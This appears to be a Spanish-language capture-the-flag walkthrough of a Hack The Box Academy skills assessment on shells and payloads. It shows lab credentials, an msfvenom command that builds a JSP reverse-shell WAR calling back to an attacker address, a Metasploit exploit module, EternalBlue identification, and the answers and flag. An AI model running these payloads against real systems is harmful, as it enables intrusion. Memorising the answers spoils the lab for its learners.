

<img src="/budahacksecurity/uploads/md_images/payload/sh.png" style="max-width:100%; border-radius:8px;">

---

## **Pregunta 1**

**¿Cuál es el hostname de Host-1?**
*(Formato: todo en minúsculas)*

```bash
xfreerdp /v:10.129.204.126 /u:htb-srudent /p:'HTB_@cademy_stdnt'
```

Nos conectamos vía **RDP**.
Tras iniciar sesión, notamos un archivo de credenciales en formato `.txt`. Al abrirlo, encontramos **credenciales de Tomcat para Host-1**, ya que la imagen muestra que **Host-1 es accesible a través del puerto 8080**.

<img src="/budahacksecurity/uploads/md_images/payload/sh1.png" style="max-width:100%; border-radius:8px;">

Generamos un payload usando `msfvenom`:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=192.168.1.131 LPORT=4444 -f war -o shell.war
```

Una vez creado el payload, lo subimos a **Tomcat**, accedemos al payload, y recibimos nuestra conexión de reverse shell.

<img src="/budahacksecurity/uploads/md_images/payload/sh2.png" style="max-width:100%; border-radius:8px;">

Solicitamos el hostname y respondemos la primera pregunta:

```bash
hostname --> shells-winsvr
```

---

## **Pregunta 2**

**Explota el objetivo y obtén una sesión de shell. Envía el nombre de la carpeta ubicada en `C:\Shares\`.**
*(Formato: todo en minúsculas)*

```bash
cd \
cd Shares
dev-share
```

---

## **Pregunta 3**

**¿Qué distribución de Linux corre en Host-2?**
*(Formato: nombre de la distribución, todo en minúsculas)*

```bash
nmap -p- --open --min-rate 5000 -Pn -n -sSV blog.inlanefreight.local

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
MAC Address: 00:50:56:B0:61:3C (VMware)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

La respuesta es:

```
ubuntu
```

---

## **Pregunta 4**

**¿En qué lenguaje está escrita la shell que se carga al usar el exploit `50064.rb`?**

```
php
```

---

## **Pregunta 5**

**Explota el sitio del blog y establece una sesión de shell en el sistema operativo objetivo. Envía el contenido de `/customscripts/flag.txt`.**

Iniciamos sesión en el blog usando las credenciales encontradas anteriormente en el archivo `.txt`:

```
admin
admin123!@#
```

<img src="/budahacksecurity/uploads/md_images/payload/sh3.png" style="max-width:100%; border-radius:8px;">

Una vez dentro, podemos ver referencias a la vulnerabilidad **50064.rb**.

Copiamos el archivo del exploit:

```bash
cp /usr/share/exploitdb/exploits/php/webapps/50064.rb
```

Lanzamos Metasploit:

```bash
msfconsole -q
reload_all
use exploit/50064.rb
options
```

<img src="/budahacksecurity/uploads/md_images/payload/sh4.png" style="max-width:100%; border-radius:8px;">

Obtenemos el archivo `flag.txt`:

```bash
cat /customscripts/flag.txt

B1nD_Shells_r_cool
```

---

## **Pregunta 6**

**¿Cuál es el hostname de Host-3?**

```bash
nmap -F -A --min-rate 5000 -Pn -n -sS 172.16.1.13 -vvv
```

<img src="/budahacksecurity/uploads/md_images/payload/sh5.png" style="max-width:100%; border-radius:8px;">

---

## **Pregunta 8**

**Explota y obtén una sesión de shell en Host-3. Luego envía el contenido de**
`C:\Users\Administrator\Desktop\Skills-flag.txt`

```bash
nmap -p445 --min-rate 5000 --scripts "vuln" -Pn -n -vvv 172.16.1.13
```
<img src="/budahacksecurity/uploads/md_images/payload/sh6.png" style="max-width:100%; border-radius:8px;">

Podemos ver que **Host-3 es vulnerable a EternalBlue**.

<img src="/budahacksecurity/uploads/md_images/payload/sh7.png" style="max-width:100%; border-radius:8px;">

Obtenemos la flag:

```bash
type C:\Users\Administrator\Desktop\Skills-flag.txt
```

